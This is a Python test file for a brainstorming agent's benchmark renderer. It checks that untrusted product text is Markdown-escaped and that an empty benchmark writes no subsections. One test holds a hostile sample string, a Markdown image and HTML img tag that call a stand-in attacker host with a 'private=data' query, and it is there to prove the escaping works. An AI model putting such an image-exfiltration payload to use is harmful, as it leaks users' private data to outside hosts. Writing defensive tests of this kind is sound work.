"""Benchmark rendering preserves sourced text and the captured owner selections."""

from pydantic import HttpUrl

from brainstorm_agent.core.enums import Language
from brainstorm_agent.core.models import BenchmarkSnapshot
from brainstorm_agent.core.research import Product, ResearchSynthesis, escape_markdown
from brainstorm_agent.services.document_sections import sections_markdown
from brainstorm_agent.services.research_document import benchmark_section


def test_benchmark_escapes_untrusted_markdown() -> None:

    hostile = '![x](https://attacker.invalid/?private=data)<img src="https://attacker.invalid">'
    product = Product(
        name=hostile,
        url=HttpUrl("https://example.com/product"),
        summary=hostile,
        key_features=[hostile],
        pricing=hostile,
        evidence_urls=[HttpUrl("https://example.com/product")],
    )
    benchmark = BenchmarkSnapshot(
        version=1,
        selected_ids=[],
        synthesis=ResearchSynthesis(
            products=[product],
            features=[],
            assumptions=[hostile],
            open_questions=[hostile],
        ),
    )
    markdown = sections_markdown([benchmark_section(benchmark, Language.EN)])
    assert hostile not in markdown
    assert escape_markdown(hostile) in markdown
    assert "\\!\\[x\\]" in markdown


def test_a_benchmark_without_results_writes_no_empty_part() -> None:
    benchmark = BenchmarkSnapshot(
        version=1,
        selected_ids=[],
        synthesis=ResearchSynthesis(products=[], features=[], assumptions=[], open_questions=[]),
    )

    markdown = sections_markdown([benchmark_section(benchmark, Language.EN)])

    assert "## Benchmark" in markdown
    assert "###" not in markdown
